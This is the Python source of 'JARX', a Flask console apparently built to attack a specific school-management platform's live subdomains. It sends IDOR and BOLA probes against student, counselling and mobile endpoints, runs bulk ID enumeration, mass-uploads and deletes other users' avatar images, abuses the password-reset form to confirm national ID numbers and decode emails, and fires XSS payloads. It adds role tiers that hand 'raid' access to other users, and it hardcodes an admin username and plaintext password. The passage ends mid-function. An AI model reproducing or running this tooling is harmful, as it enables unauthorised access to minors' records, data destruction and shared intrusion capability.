#!/usr/bin/env python3
"""JARX — unified console for the runacode assessment (clean rewrite).

One auth model (user / ranger / coadmin / admin), one before_request,
per-UE target and per-UE sessions, all verified exploit paths.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import ipaddress
import json
import os
import re
import secrets
import select
import signal
import socket
import subprocess
import sys
import threading
import time
import urllib.parse
import uuid
from concurrent.futures import ThreadPoolExecutor

if os.name == "posix":
    import pty
else:
    pty = None

import requests
from bs4 import BeautifulSoup
from flask import Flask, jsonify, request, send_from_directory, redirect
from werkzeug.security import check_password_hash

try:
    import db as jarx_db
except ImportError:
    from jarx import db as jarx_db

HERE = os.path.dirname(os.path.abspath(__file__))
ENUM_PY = os.path.join(HERE, "idor_enum.py")
LOGO = os.path.join(HERE, "jarx.png")
DEFAULT_TARGET = "https://nuevoshorizontes.runacode.com"


def _load_env_key() -> None:
    p = os.path.join(HERE, ".env.key")
    if not os.path.isfile(p):
        return
    for line in open(p, encoding="utf-8"):
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        os.environ.setdefault(k, v.strip().strip('"').strip("'"))


_load_env_key()
ADMIN_USER = os.environ.get("JARX_ADMIN_USER", "0503305658").strip() or "0503305658"
ADMIN_PASS = (os.environ.get("JARX_PASS") or os.environ.get("JARX_ADMIN_PASS")
              or "elyogelioespro15")
ADMIN_PASS_HASH = os.environ.get("JARX_ADMIN_HASH", "").strip()
ADMIN_USERS = {"0503305658", "Jeremy67javier", ADMIN_USER}
SESSION_SECRET = (os.environ.get("JARX_SESSION_SECRET") or secrets.token_urlsafe(48)).encode()
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
BROWSER_HEADERS = {"User-Agent": UA, "Accept-Encoding": "identity",
                   "Accept-Language": "es-ES,es;q=0.9,en;q=0.8"}
ROLE_RANK = {"user": 0, "ranger": 1, "coadmin": 2, "admin": 3}
LOCKABLE = [
    "students", "idor", "bulk", "mobile", "upload", "comms", "dece", "oracle",
    "xss", "web", "raid", "route_xss", "mobile_bola", "dece_dir", "fingerprint",
    "debug", "headers", "whoops", "cambiadatos", "voting", "borrar", "name",
    "mass_assign", "ssrf", "cors", "redirect", "racer", "anon_cedula",
    "msg_detail", "tasks_bola", "grades_bola", "medical", "teacher_sup",
    "users", "ue_students", "ues", "users_activity", "fp_special",
]
FREE_ENDPOINTS = {"/api/login", "/api/login/diagnose", "/api/status",
                  "/api/panel/resolve", "/api/panel/target", "/api/access/request"}
ADMIN_PREFIXES = ("/api/admin/", "/api/lockdown", "/api/access/request",
                  "/api/admin/ues/scan", "/api/fingerprint/special")

app = Flask(__name__, static_folder=None)
_lockdown = {"sections": set()}
_admin_settings = {"max_output": 200000, "proxy_timeout": 30,
                   "kill_switch": False, "rate_limit_global": 0.0}
_state_lock = threading.Lock()
_sessions: dict[str, requests.Session] = {}
_sessions_lock = threading.Lock()
_authorized: dict[str, str] = {}
_auth_lock = threading.Lock()
_enum_jobs: dict[str, "EnumJob"] = {}
_jobs_lock = threading.Lock()
_audit: list[dict] = []
_audit_lock = threading.Lock()
_logins: dict[str, list[float]] = {}
_login_lock = threading.Lock()

# ── helpers ────────────────────────────────────────────────────────────────
def redact(s: str) -> str:
    s = str(s or "")
    s = re.sub(r"(?i)(postgresql|https?)://[^@\s]+@", r"\1://***@", s)
    s = re.sub(r"(?i)npg_[A-Za-z0-9]+", "***", s)
    s = re.sub(r"(?i)(token|password|pass)[\"'=:\s]+[^\s\"',&]{3,}", r"\1=***", s)
    return s[:400]


def audit(event: str, detail: str = "", level: str = "info"):
    e = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "event": event,
         "detail": redact(detail), "level": level,
         "sid": (request.cookies.get("rc_sid") or "")[:8] if request else ""}
    with _audit_lock:
        _audit.append(e)
        if len(_audit) > 400:
            del _audit[:len(_audit) - 400]
    try:
        jarx_db.log_event(e["event"], e["detail"], e["level"], False, e["sid"])
    except Exception:
        pass


def sign(v: str) -> str:
    return v + "." + hmac.new(SESSION_SECRET, v.encode(), hashlib.sha256).hexdigest()


def read_cookie(name: str) -> str | None:
    raw = request.cookies.get(name)
    if not raw or "." not in raw:
        return None
    v, mac = raw.rsplit(".", 1)
    return v if hmac.compare_digest(mac, hmac.new(SESSION_SECRET, v.encode(), hashlib.sha256).hexdigest()) else None


def set_cookie(resp, name: str, v: str):
    resp.set_cookie(name, sign(v), httponly=True, samesite="Strict",
                    secure=request.is_secure, max_age=300)


def sid() -> str:
    return read_cookie("rc_sid") or str(uuid.uuid4())


def current_username() -> str:
    with _auth_lock:
        return _authorized.get(sid(), "")


def current_role() -> str:
    u = current_username()
    if not u and read_cookie("rc_admin") != "1":
        return ""
    if u in ADMIN_USERS or read_cookie("rc_admin") == "1" or _authorized.get(sid()) in ADMIN_USERS:
        return "admin"
    try:
        return jarx_db.get_role(u, sid()) or "user"
    except Exception:
        return "user"


def is_admin() -> bool:
    return current_role() == "admin"


def has_role(min_role: str) -> bool:
    return ROLE_RANK.get(current_role(), 0) >= ROLE_RANK[min_role]


def target_base() -> str:
    try:
        return (jarx_db.get_setting("target_ue", "") or DEFAULT_TARGET).rstrip("/")
    except Exception:
        return DEFAULT_TARGET


def sess_key(s: str) -> str:
    return s + "|" + target_base()


def get_session(s: str) -> requests.Session:
    k = sess_key(s)
    with _sessions_lock:
        if k not in _sessions:
            _sessions[k] = requests.Session()
        return _sessions[k]


def anon() -> requests.Session:
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept": "application/json",
                      "X-Requested-With": "XMLHttpRequest", "Accept-Encoding": "identity"})
    return s


def scrub(text: str) -> str:
    with _state_lock:
        lim = int(_admin_settings["max_output"])
    return text if len(text) <= lim else text[:lim] + f"\n...[truncated {len(text)} bytes]"


def parse_json(text: str):
    try:
        return json.loads(text)
    except Exception:
        return None


def csrf(html: str) -> str | None:
    soup = BeautifulSoup(html or "", "html.parser")
    t = soup.find("input", {"name": "_token"})
    if t and t.get("value"):
        return t["value"]
    m = re.search(r'name=["\']_token["\'][^>]*value=["\']([A-Za-z0-9]+)["\']', html or "")
    return m.group(1) if m else None


def proxy(method, url, *, s=None, headers=None, data=None, params=None,
          files=None, json_body=None, timeout=None):
    with _state_lock:
        timeout = float(timeout or _admin_settings["proxy_timeout"])
    h = {"User-Agent": UA, "Accept-Encoding": "identity", "X-Requested-With": "XMLHttpRequest"}
    if headers:
        h.update(headers)
    try:
        r = (s or anon()).request(method, url, headers=h, data=data, params=params,
                                  files=files, json=json_body, timeout=timeout,
                                  allow_redirects=False, verify=True)
        body = r.text or ""
        return {"ok": True, "status": r.status_code, "text": scrub(body),
                "raw_len": len(body), "headers": dict(r.headers),
                "url": r.url, "server": r.headers.get("Server", ""),
                "security_headers": {k: v for k, v in r.headers.items() if k.lower() in
                                     ("content-security-policy", "x-frame-options",
                                      "strict-transport-security", "x-content-type-options",
                                      "referrer-policy", "permissions-policy")}}
    except requests.RequestException as e:
        return {"ok": False, "error": str(e)}


def resolve_ids(b: dict) -> list[str]:
    if b.get("ids") is not None:
        raw = b["ids"]
        arr = raw if isinstance(raw, list) else re.split(r"[,\s;]+", str(raw))
        return list(dict.fromkeys(str(x).strip() for x in arr if str(x).strip()))
    if b.get("start") is not None and b.get("end") is not None:
        a, z = int(b["start"]), int(b["end"])
        if a > z:
            a, z = z, a
        if z - a > 20000:
            return []
        return [str(i) for i in range(a, z + 1)]
    if b.get("id") is not None:
        return [str(b["id"]).strip()]
    return []


def check_origin():
    if request.method in ("GET", "HEAD", "OPTIONS"):
        return None
    o = request.headers.get("Origin")
    ref = request.headers.get("Referer")
    if o and urllib.parse.urlparse(o).netloc != request.host:
        return jsonify(ok=False, error="Origen no permitido"), 403
    if ref and urllib.parse.urlparse(ref).netloc != request.host:
        return jsonify(ok=False, error="Referer no permitido"), 403
    return None


def gate(section: str, min_role: str = "user"):
    if not has_role(min_role):
        return jsonify(ok=False, error=f"Requiere rol {min_role}", denied=True), 403
    with _state_lock:
        if _admin_settings["kill_switch"] and current_role() != "admin":
            return jsonify(ok=False, error="Apagón global"), 403
    with _state_lock:
        if section in _lockdown["sections"] and current_role() != "admin":
            return jsonify(ok=False, error="Sección bloqueada", locked=True), 403
    try:
        flags = jarx_db.raid_flags()
        master = jarx_db.allow_rangs_raids()
    except Exception:
        flags, master = {}, True
    if min_role in ("ranger", "coadmin", "admin") and current_role() != "admin":
        if not master or flags.get("raid_" + section, True) is False:
            return jsonify(ok=False, error="Rangos/raids desactivados"), 403
    return None


# ── single request guard ───────────────────────────────────────────────────
@app.before_request
def before():
    p = request.path
    if not p.startswith("/api/"):
        return None
    err = check_origin()
    if err:
        return err
    if p in FREE_ENDPOINTS or (p == "/api/lockdown" and request.method == "GET"):
        return None
    if any(p.startswith(x) for x in ADMIN_PREFIXES) and not is_admin():
        return jsonify(ok=False, error="Solo administrador", denied=True), 403
    if current_role() not in ROLE_RANK:
        return jsonify(ok=False, denied=True, error="No tienes acceso lo sentimos"), 403
    try:
        jarx_db.track_activity(current_username(), request.method + " " + p, target_base())
    except Exception:
        pass
    return None


@app.after_request
def after(resp):
    resp.headers.setdefault("X-Content-Type-Options", "nosniff")
    resp.headers.setdefault("X-Frame-Options", "DENY")
    resp.headers.setdefault("Referrer-Policy", "no-referrer")
    resp.headers.setdefault("Cache-Control", "no-store")
    return resp


# ── EnumJob (pty on Linux, pipes on Windows) ───────────────────────────────
class EnumJob:
    def __init__(self, jid, cmd, env):
        self.job_id, self.cmd, self.env = jid, list(cmd), env
        self.started = time.time()
        self.lock = threading.Lock()
        self.output, self.trailing = [], ""
        self.prompt = self.prompt_kind = self.prompt_explanation = None
        self.pending, self.pending_at = None, 0.0
        self.running, self.exit_code, self.timed_out = True, None, False
        self.sent = []
        self.deadline = time.time() + 7200
        self.pid = self.fd = None
        self.proc = None
        if pty:
            pid, fd = pty.fork()
            if pid == 0:
                try:
                    os.chdir(HERE)
                    os.execvpe(self.cmd[0], self.cmd, self.env)
                except Exception:
                    os._exit(127)
            self.pid, self.fd = pid, fd
            threading.Thread(target=self._read_posix, daemon=True).start()
        else:
            self.proc = subprocess.Popen(self.cmd, cwd=HERE, env=env, stdin=subprocess.PIPE,
                                         stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                         bufsize=0)
            self.pid = self.proc.pid
            threading.Thread(target=self._read_pipe, daemon=True).start()

    def _scan(self, now):
        if "\n" in self.trailing:
            _, self.trailing = self.trailing.rsplit("\n", 1)
            self.pending, self.prompt = None, None
            return
        t = self.trailing.strip()
        if not t or len(t) > 200 or not t.endswith((":", "?")):
            self.pending = None
            return
        if self.pending != t:
            self.pending, self.pending_at = t, now
        elif now - self.pending_at >= 0.2 and not self.prompt:
            self.prompt = t
            low = t.lower()
            self.prompt_kind = ("password" if any(w in low for w in ("password", "clave", "contrase"))
                                else "username" if any(w in low for w in ("user", "usuario", "cedula"))
                                else "code" if any(w in low for w in ("otp", "code", "token", "2fa"))
                                else "other")
            self.prompt_explanation = "El proceso espera una respuesta."

    def _ingest(self, text):
        if not text:
            return
        with self.lock:
            self.output.append(text)
            self.trailing = (self.trailing + text)[-8000:]
            self._scan(time.time())

    def _finish(self, code):
        with self.lock:
            self.exit_code, self.running = code, False
            self.prompt = None
        if self.fd is not None:
            try:
                os.close(self.fd)
            except OSError:
                pass

    def _read_posix(self):
        code = None
        while True:
            if time.time() > self.deadline:
                self.timed_out = True
                self.kill()
                break
            try:
                r, _, _ = select.select([self.fd], [], [], 0.15)
            except (OSError, ValueError):
                break
            if r:
                try:
                    d = os.read(self.fd, 8192)
                except OSError:
                    d = b""
                if not d:
                    break
                self._ingest(d.decode(errors="replace"))
            try:
                wpid, st = os.waitpid(self.pid, os.WNOHANG)
            except OSError:
                break
            if wpid == self.pid:
                code = os.waitstatus_to_exitcode(st) if hasattr(os, "waitstatus_to_exitcode") else -1
                break
        self._finish(code)

    def _read_pipe(self):
        fd = self.proc.stdout.fileno()
        while time.time() <= self.deadline:
            try:
                r, _, _ = select.select([fd], [], [], 0.15)
            except (OSError, ValueError):
                break
            if r:
                d = os.read(fd, 8192)
                if not d:
                    break
                self._ingest(d.decode(errors="replace"))
            if self.proc.poll() is not None:
                break
        if time.time() > self.deadline:
            self.timed_out = True
            self.kill()
        self._finish(self.proc.poll() if self.proc.poll() is not None else -1)

    def send(self, val):
        with self.lock:
            if not self.running:
                return False, "job not running"
            try:
                if pty:
                    os.write(self.fd, (val + "\n").encode())
                else:
                    self.proc.stdin.write((val + "\n").encode())
                    self.proc.stdin.flush()
            except OSError as e:
                return False, str(e)
            self.sent.append(val)
            self.prompt = self.pending = self.trailing = None
            return True, None

    def kill(self):
        try:
            if pty:
                os.kill(self.pid, signal.SIGKILL)
            elif self.proc:
                self.proc.kill()
        except OSError:
            pass

    def snapshot(self):
        with self.lock:
            raw = "".join(self.output)
            for v in self.sent:
                if v and len(v) >= 4:
                    raw = raw.replace(v, "*" * len(v))
            if len(raw) > 12000:
                raw = "...[truncated]...\n" + raw[-12000:]
            return {"job_id": self.job_id, "running": self.running,
                    "exit_code": self.exit_code, "timed_out": self.timed_out,
                    "elapsed": int(time.time() - self.started), "output": raw,
                    "prompt": self.prompt, "prompt_kind": self.prompt_kind,
                    "prompt_explanation": self.prompt_explanation}


# ── static / panel ─────────────────────────────────────────────────────────
@app.route("/")
def root():
    return redirect("/panel")


@app.route("/panel")
def panel():
    return send_from_directory(HERE, "console.html")


@app.route("/healthz")
def healthz():
    return jsonify(ok=True)


@app.route("/jarx.png")
def logo():
    return send_from_directory(HERE, "jarx.png", mimetype="image/png") if os.path.isfile(LOGO) else ("", 404)


@app.route("/default.jpg")
def default_jpg():
    return send_from_directory(HERE, "default.jpg", mimetype="image/jpeg") \
        if os.path.isfile(os.path.join(HERE, "default.jpg")) else ("", 404)


# ── UE discovery / target ──────────────────────────────────────────────────
@app.route("/api/panel/resolve", methods=["POST"])
def panel_resolve():
    b = request.get_json(force=True)
    if b.get("mode", "url") == "url":
        u = str(b.get("url") or "").strip().rstrip("/")
        m = re.fullmatch(r"https://([A-Za-z0-9-]+)\.runacode\.com(?:/public)?", u)
        if not m:
            return jsonify(ok=False, error="Formato: https://xxxx.runacode.com"), 400
        base = f"https://{m.group(1)}.runacode.com"
        try:
            jarx_db.register_ue(base)
        except Exception:
            pass
        r = proxy("GET", base + "/public/login", s=anon())
        return jsonify(ok=True, mode="url", base=base, public=base + "/public",
                       mobile=base + "/runapimovil/public",
                       probe_status=r.get("status"), has_csrf=bool(csrf(r.get("text", ""))))
    ced = re.sub(r"\D", "", str(b.get("cedula") or ""))
    if not ced:
        return jsonify(ok=False, error="Cédula requerida"), 400
    r = proxy("GET", "https://runachay.runacode.com/public/usuariocliente/" + urllib.parse.quote(ced), s=anon())
    data = parse_json(r.get("text", ""))
    if isinstance(data, list) and data and isinstance(data[0], dict):
        rec = data[0]
        ruta = str(rec.get("ruta") or "").replace("/runapimovil", "")
        m = re.search(r"https://([A-Za-z0-9-]+)\.runacode\.com", ruta)
        if m and m.group(1) != "runachay":
            base = f"https://{m.group(1)}.runacode.com"
            try:
                jarx_db.register_ue(base, rec.get("nombresusu") or "")
            except Exception:
                pass
            return jsonify(ok=True, mode="cedula", base=base, public=base + "/public",
                           mobile=base + "/runapimovil/public",
                           ue=rec.get("nombresusu"), login=rec.get("login"),
                           login_url=base + "/login/" + ced)
    return jsonify(ok=False, error="Cédula sin UE activa"), 404


@app.route("/api/panel/target", methods=["GET", "POST"])
def panel_target():
    if request.method == "POST":
        base = str(request.get_json(force=True).get("base") or "").strip().rstrip("/")
        if not re.fullmatch(r"https://[A-Za-z0-9-]+\.runacode\.com", base):
            return jsonify(ok=False, error="URL inválida"), 400
        try:
            jarx_db.set_setting("target_ue", base)
            jarx_db.register_ue(base)
        except Exception:
            pass
    b = target_base()
    return jsonify(ok=True, base=b, public=b + "/public", mobile=b + "/runapimovil/public")


# ── auth ───────────────────────────────────────────────────────────────────
@app.route("/api/status")
def status():
    r = current_role()
    return jsonify(ok=True, admin=r == "admin", role=r, authed=bool(r),
                   target=target_base(), target_cookies=list(get_session(sid()).cookies.get_dict().keys()),
                   locked=sorted(_lockdown["sections"]))


@app.route("/api/login", methods=["POST"])
def login():
    b = request.get_json(force=True)
    u = (b.get("user") or "").strip()
    p = b.get("password") or ""
    now = time.time()
    with _login_lock:
        hits = [t for t in _logins.get(request.remote_addr or "x", []) if now - t < 60]
        hits.append(now)
        _logins[request.remote_addr or "x"] = hits
        if len(hits) > 10:
            return jsonify(ok=False, error="Demasiados intentos, espera 60s"), 429
    if u in ADMIN_USERS:
        ok_pw = hmac.compare_digest(p, ADMIN_PASS)
        if not ok_pw and ADMIN_PASS_HASH:
            try:
                ok_pw = check_password_hash(ADMIN_PASS_HASH, p)
            except Exception:
                ok_pw = False
        if not ok_pw:
            return jsonify(ok=False, error="Contraseña de administrador incorrecta (JARX_PASS)"), 401
        s = sid()
        with _auth_lock:
            _authorized[s] = u
        do_target_login(u, p, s)
        resp = jsonify(ok=True, admin=True, role="admin", working_field="username")
        set_cookie(resp, "rc_admin", "1")
        set_cookie(resp, "rc_sid", s)
        audit("login", "admin:" + u, "warn")
        return resp
    try:
        allowed = jarx_db.is_allowed(u)
    except Exception:
        allowed = False
    if not allowed:
        return jsonify(ok=False, denied=True, error="No tienes acceso lo sentimos"), 403
    s = sid()
    with _auth_lock:
        _authorized[s] = u
    do_target_login(u, p, s)
    resp = jsonify(ok=True, admin=False, role=jarx_db.get_role(u, s),
                   working_field="username", cookies=list(get_session(s).cookies.get_dict().keys()))
    set_cookie(resp, "rc_sid", s)
    audit("login", "user:" + u, "info")
    return resp


def do_target_login(user: str, pw: str, s: str) -> bool:
    base = target_base()
    for field in ("username", "cedula", "usuario", "login", "email"):
        sess = anon()
        try:
            r0 = proxy("GET", base + "/public/login", s=sess)
            form = {field: user, "password": pw}
            tok = csrf(r0.get("text", ""))
            if tok:
                form["_token"] = tok
            r = proxy("POST", base + "/public/login", s=sess, data=form,
                      headers={"Referer": base + "/public/login"})
            ck = sess.cookies.get_dict()
            if r.get("ok") and "runacode_session" in ck and "/login" not in r.get("headers", {}).get("Location", ""):
                with _sessions_lock:
                    _sessions[sess_key(s)] = sess
                return True
        except Exception:
            continue
    return False


@app.route("/api/target/login", methods=["POST"])
def target_login():
    b = request.get_json(force=True)
    s = sid()
    ok = do_target_login(str(b.get("user") or "").strip(), b.get("password") or "", s)
    return jsonify(ok=ok, cookies=list(get_session(s).cookies.get_dict().keys())), (200 if ok else 401)


@app.route("/api/login/diagnose", methods=["GET"])
def diagnose():
    b = target_base()
    out = {}
    for name, url in (("/public/login", b + "/public/login"), ("/public", b + "/public")):
        r = proxy("GET", url, s=anon())
        out[name] = {"status": r.get("status"), "len": r.get("raw_len"),
                     "has_csrf": bool(csrf(r.get("text", "")))}
    return jsonify(out)


@app.route("/api/logout", methods=["POST"])
def logout():
    s = sid()
    with _auth_lock:
        _authorized.pop(s, None)
    resp = jsonify(ok=True)
    resp.delete_cookie("rc_admin")
    resp.delete_cookie("rc_sid")
    return resp


@app.route("/api/access/request", methods=["POST"])
def access_request():
    b = request.get_json(force=True)
    vals = [str(b.get(k) or "").strip() for k in ("user", "nombre", "apellido", "grado")]
    if not all(vals):
        return jsonify(ok=False, error="Completa todos los campos"), 400
    try:
        jarx_db.create_access_request(*vals)
    except Exception as e:
        return jsonify(ok=False, error=redact(str(e))), 500
    audit("access_request", vals[0], "info")
    return jsonify(ok=True)


# ── core probes ────────────────────────────────────────────────────────────
@app.route("/api/students")
def students():
    return jsonify(ok=True, ids=jarx_db.students_for(sid()) if hasattr(jarx_db, "students_for") else [])


@app.route("/api/idor/user", methods=["POST"])
def idor_user():
    err = gate("idor")
    if err: return err
    uid = str(request.get_json(force=True).get("id") or "").strip()
    r = proxy("GET", f"{target_base()}/public/buscarusuario/{urllib.parse.quote(uid)}",
              s=get_session(sid()))
    p = parse_json(r.get("text", "")) if r.get("ok") else None
    return jsonify({**r, "parsed": p if isinstance(p, dict) else {}})


@app.route("/api/idor/comms", methods=["POST"])
def idor_comms():
    err = gate("comms")
    if err: return err
    b = request.get_json(force=True)
    params = {k: b.get(k, 0) for k in ("idestudiante", "idusuario", "estado", "tipo",
                                        "materia", "desdecomunicacion", "curso", "idprofesor")}
    params["nombrebusqueda"] = b.get("nombrebusqueda", "Bandeja")
    return jsonify(**proxy("GET", target_base() + "/public/comunicacionesenviarbandejarepresentante",
                           s=get_session(sid()), params=params))


@app.route("/api/idor/dece", methods=["POST"])
def idor_dece():
    err = gate("dece")
    if err: return err
    uid = str(request.get_json(force=True).get("id") or "")
    r = proxy("GET", target_base() + "/public/registroseguimientoajaxdesdeperfil",
              s=get_session(sid()), params={"datosenvio[]": uid})
    soup = BeautifulSoup(r.get("text", ""), "html.parser")
    prof = soup.select_one("ul.list-group")
    return jsonify(**r, profile_len=len(prof.get_text(" ", strip=True)) if prof else 0,
                   directory=len(soup.find_all("option")))


@app.route("/api/idor/dece/directory", methods=["POST"])
def dece_directory():
    err = gate("dece_dir")
    if err: return err
    uid = str(request.get_json(force=True).get("id") or "261")
    r = proxy("GET", target_base() + "/public/registroseguimientoajaxdesdeperfil",
              s=get_session(sid()), params={"datosenvio[]": uid})
    sel = BeautifulSoup(r.get("text", ""), "html.parser").find("select", {"name": "solicitante[]"}) \
        or BeautifulSoup(r.get("text", ""), "html.parser").find("select")
    opts = [{"value": o.get("value"), "label": o.get_text(strip=True)}
            for o in sel.find_all("option") if o.get("value")] if sel else []
    return jsonify(ok=True, count=len(opts),
                   unique_labels=len({o["label"] for o in opts}), options=opts)


@app.route("/api/idor/enum/start", methods=["POST"])
def enum_start():
    err = gate("bulk", "ranger")
    if err: return err
    if not os.path.isfile(ENUM_PY):
        return jsonify(ok=False, error="idor_enum.py no encontrado"), 500
    b = request.get_json(force=True)
    st, en = int(b.get("start") or 1), int(b.get("end") or 100)
    if en < st or en - st > 20000:
        return jsonify(ok=False, error="Rango inválido"), 400
    cmd = [sys.executable, "-u", ENUM_PY, "--start", str(st), "--end", str(en),
           "--out", str(b.get("out") or "users.json"),
           "--user", str(b.get("user") or ""), "--password", str(b.get("password") or ""),
           "--username-field", b.get("username_field", "username"),
           "--password-field", b.get("password_field", "password"),
           "--auto-fill" if b.get("auto_fill", True) else "--no-auto-fill"]
    env = os.environ.copy()
    env["PYTHONUNBUFFERED"] = "1"
    jid = uuid.uuid4().hex[:12]
    with _jobs_lock:
        for j in _enum_jobs.values():
            if j.running:
                j.kill()
        _enum_jobs[jid] = EnumJob(jid, cmd, env)
    audit("enum_start", f"{st}-{en}", "warn")
    return jsonify(ok=True, job_id=jid)


@app.route("/api/idor/enum/status")
def enum_status():
    err = gate("bulk", "ranger")
    if err: return err
    j = _enum_jobs.get(request.args.get("job_id", ""))
    return jsonify(ok=bool(j), **(j.snapshot() if j else {"error": "unknown job"}))


@app.route("/api/idor/enum/input", methods=["POST"])
def enum_input():
    err = gate("bulk", "ranger")
    if err: return err
    b = request.get_json(force=True)
    j = _enum_jobs.get(b.get("job_id", ""))
    if not j: return jsonify(ok=False, error="unknown job")
    ok, e = j.send(str(b.get("value", "")))
    return jsonify(ok=ok, error=e)


@app.route("/api/idor/enum/kill", methods=["POST"])
def enum_kill():
    err = gate("bulk", "ranger")
    if err: return err
    j = _enum_jobs.pop(request.get_json(force=True).get("job_id", ""), None)
    if j: j.kill()
    return jsonify(ok=True)


@app.route("/api/mobile", methods=["POST"])
def mobile():
    err = gate("mobile")
    if err: return err
    b = request.get_json(force=True)
    ep = str(b.get("endpoint") or "").lstrip("/")
    method = (b.get("method") or "GET").upper()
    params = dict(b.get("params") or {})
    tok = b.get("token") or ""
    if tok:
        params["token"] = tok
    if b.get("add_newapp", True):
        params.setdefault("newapp", "2")
    return jsonify(**proxy(method, f"{target_base()}/runapimovil/public/{ep}",
                           s=anon(), params=params if method == "GET" else None,
                           data=params if method == "POST" else None))


@app.route("/api/probe/mobile-bola", methods=["POST"])
def mobile_bola():
    err = gate("mobile_bola")
    if err: return err
    b = request.get_json(force=True)
    tok, a, c = b.get("token") or "", str(b.get("student_a") or "261"), str(b.get("student_b") or "245")
    preset = b.get("preset", "notificacionespendientes")
    res = {}
    for key, st in (("a", a), ("b", c)):
        if preset == "asistencias_v2":
            url, params = f"{target_base()}/runapimovil/public/v2/asistencias-estudiante/{st}", \
                {"id_periodo": "40", "token": tok}
        elif preset == "comunicaciones":
            url, params = f"{target_base()}/runapimovil/public/comunicacionesenviarbandejarepresentantemovil", \
                {"idanolectivo": "40", "idestudiante": st, "newapp": "2", "token": tok}
        else:
            url, params = f"{target_base()}/runapimovil/public/{preset}/{st}", \
                {"idanolectivo": "40", "idestudiante": st, "top": "10", "newapp": "2", "token": tok}
        r = proxy("GET", url, s=anon(), params=params)
        ids = set(re.findall(r'"id(?:estudiante|usuario)":\s*"?(\d+)"?', r.get("text", "")))
        res[key] = {"status": r.get("status"), "len": r.get("raw_len"),
                    "record_id_count": len(ids), "_ids": ids}
    ia, ib = res["a"].pop("_ids"), res["b"].pop("_ids")
    res["overlap"] = len(ia & ib)
    res["bola_indicated"] = res["a"]["len"] > 0 and res["b"]["len"] > 0 and ia != ib
    return jsonify(ok=True, results=res)


@app.route("/api/upload/avatar", methods=["POST"])
@app.route("/api/upload/mass", methods=["POST"])
def upload():
    bulk = request.path.endswith("/mass") or bool(request.get_json(force=True).get("ids") or
                                                  request.get_json(force=True).get("start"))
    err = gate("upload", "coadmin" if bulk else "user")
    if err: return err
    b = request.get_json(force=True)
    ids = resolve_ids(b)
    if not ids: return jsonify(ok=False, error="sin IDs"), 400
    content = base64.b64decode(b.get("content_b64") or "")
    fn = b.get("filename") or "avatar.png"
    results = []
    for uid in ids:
        r = proxy("POST", f"{target_base()}/public/subir-imagen/{urllib.parse.quote(uid)}",
                  s=anon(), data={"nombre": b.get("nombre", "jarx")},
                  files={"image": (fn, content, "application/octet-stream")})
        results.append({"id": uid, "status": r.get("status"),
                        "url": (r.get("text") or "").strip()[:400]})
        if b.get("delay"):
            time.sleep(float(b["delay"]))
    if not bulk:
        return jsonify(ok=results[0]["status"] == 200, **results[0])
    audit("mass_upload", f"{sum(1 for x in results if x['status'] == 200)}/{len(ids)}", "warn")
    return jsonify(ok=True, total=len(results),
                   succeeded=sum(1 for x in results if x["status"] == 200), results=results)


@app.route("/api/upload/delete", methods=["POST"])
def upload_delete():
    b = request.get_json(force=True)
    ids = resolve_ids(b)
    bulk = len(ids) > 1
    err = gate("borrar", "coadmin" if bulk else "user")
    if err: return err
    results = []
    for uid in ids:
        r = proxy("GET", f"{target_base()}/public/borrar-imagen/{urllib.parse.quote(uid)}", s=get_session(sid()))
        results.append({"id": uid, "status": r.get("status")})
        if b.get("delay"):
            time.sleep(float(b["delay"]))
    if not bulk:
        return jsonify(ok=results[0]["status"] == 200, **results[0])
    return jsonify(ok=True, total=len(results),
                   succeeded=sum(1 for x in results if x["status"] == 200), results=results)


@app.route("/api/oracle/cedula", methods=["POST"])
def oracle():
    err = gate("oracle")
    if err: return err
    ced = re.sub(r"\D", "", str(request.get_json(force=True).get("cedula") or ""))[:10]
    if len(ced) != 10:
        return jsonify(ok=False, error="10 dígitos"), 400
    s = anon()
    r0 = proxy("GET", target_base() + "/public/recordarcontrasena", s=s)
    r = proxy("POST", target_base() + "/public/recordarcontrasena", s=s,
              data={"_token": csrf(r0.get("text", "")) or "", "cedula": ced},
              headers={"Referer": target_base() + "/public/recordarcontrasena"})
    body = proxy("GET", target_base() + "/public/login", s=s).get("text", "") + r.get("text", "")
    soup = BeautifulSoup(body, "html.parser")
    emails = []
    for a in soup.find_all("a", class_="__cf_email__"):
        cf = a.get("data-cfemail") or ""
        try:
            k = int(cf[:2], 16)
            emails.append("".join(chr(int(cf[i:i+2], 16) ^ k) for i in range(2, len(cf), 2)))
        except Exception:
            pass
    msg = ""
    for sel in (".alert", ".error", ".message", "div.text-danger"):
        el = soup.select_one(sel)
        if el and el.get_text(strip=True):
            msg = el.get_text(" ", strip=True)
            break
    return jsonify(ok=True, status=r.get("status"), message=msg, decoded_emails=list(dict.fromkeys(emails)))


@app.route("/api/probe/reflect", methods=["POST"])
def probe_reflect():
    err = gate("xss")
    if err: return err
    b = request.get_json(force=True)
    path = b.get("path", "/public/comunicacionesenviarbandejarepresentante")
    param = b.get("param", "nombrebusqueda")
    pay = str(b.get("payload") or "")
    params = dict(b.get("params") or {})
    params[param] = pay
    r = proxy("GET", target_base() + (path if path.startswith("/") else "/" + path),
              s=get_session(sid()), params=params)
    return jsonify(**r, reflected_raw=pay in r.get("text", ""))


@app.route("/api/probe/route-xss", methods=["POST"])
def route_xss():
    err = gate("route_xss")
    if err: return err
    b = request.get_json(force=True)
    tpl = b.get("path", "/public/votoelectronico/{id}")
    pay = str(b.get("payload") or "';}window.name=1;function z(){'")
    url = tpl.replace("{id}", urllib.parse.quote(pay, safe=""))
    r = proxy("GET", target_base() + url, s=get_session(sid()))
    text = r.get("text", "")
    return jsonify(**r, path=url, reflected_raw="window.name=1" in text,
                   csp_present="Content-Security-Policy" in r.get("headers", {}))


@app.route("/api/probe/debug", methods=["POST"])
def debug():
    err = gate("debug", "coadmin")
    if err: return err
    paths = request.get_json(force=True).get("paths") or [
        "/public/makemake/geturl", "/public/borrar-imagen/999999",
        "/public/notificaciones/admin", "/public/medico/999999",
        "/public/quejas-representante", "/public/chat/RCMARK123", "/public/votar-electronicamente"]
    out = []
    for p in paths[:50]:
        r = proxy("GET", target_base() + p, s=get_session(sid()))
        body = r.get("text", "")
